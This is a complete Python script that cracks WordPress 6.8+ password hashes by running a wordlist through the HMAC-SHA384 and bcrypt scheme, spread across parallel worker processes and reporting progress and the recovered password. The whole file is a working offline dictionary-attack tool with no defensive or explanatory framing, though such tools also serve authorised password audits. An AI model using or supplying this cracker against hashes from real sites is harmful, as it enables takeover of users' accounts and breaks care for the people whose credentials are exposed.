#!/usr/bin/env python3
"""
Parallel WP 6.8+ password cracker. Splits the wordlist across N worker
processes and races them. First worker to find a match shouts and we exit.

Usage: python3 crack_wp68_parallel.py <hash> <wordlist> [workers]
"""
import base64
import hashlib
import hmac
import multiprocessing as mp
import os
import sys
import time

import bcrypt

TARGET = None  # populated per-process via initializer


def init_worker(target_hash):
    global TARGET
    TARGET = target_hash[3:].encode()  # strip "$wp"


def check_chunk(chunk):
    """Test a list of candidates. Return matching password or None."""
    for pw in chunk:
        digest = hmac.new(b"wp-sha384", pw.strip().encode(),
                          hashlib.sha384).digest()
        pre = base64.b64encode(digest)
        if bcrypt.checkpw(pre, TARGET):
            return pw
    return None


def main():
    if len(sys.argv) < 3:
        sys.exit(__doc__)
    target = sys.argv[1]
    wl_path = sys.argv[2]
    workers = int(sys.argv[3]) if len(sys.argv) > 3 else max(1, os.cpu_count() - 1)

    with open(wl_path, errors="replace") as f:
        words = [w.rstrip("\r\n") for w in f if w.strip()]

    # Split into chunks of ~8 candidates each so progress is visible
    chunk_size = 8
    chunks = [words[i:i + chunk_size] for i in range(0, len(words), chunk_size)]

    print(f"[*] Target: {target}")
    print(f"[*] Wordlist: {wl_path} ({len(words)} entries)")
    print(f"[*] Workers: {workers}, chunks of {chunk_size}")
    start = time.time()

    found = None
    tested = 0
    with mp.Pool(workers, initializer=init_worker, initargs=(target,)) as pool:
        for result in pool.imap_unordered(check_chunk, chunks, chunksize=1):
            tested += chunk_size
            if result is not None:
                found = result
                pool.terminate()
                break
            if tested % 80 == 0:
                rate = tested / (time.time() - start)
                eta = (len(words) - tested) / rate if rate else 0
                print(f"  [.] {tested:5d}/{len(words)} tried "
                      f"({rate:.1f}/s, ETA {eta:.0f}s)", flush=True)

    elapsed = time.time() - start
    if found is not None:
        print(f"\n[+] FOUND password='{found}' in {elapsed:.1f}s "
              f"({tested} candidates checked, {tested/elapsed:.1f}/s)")
        return 0
    print(f"\n[-] Exhausted {len(words)} candidates in {elapsed:.1f}s, no match.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
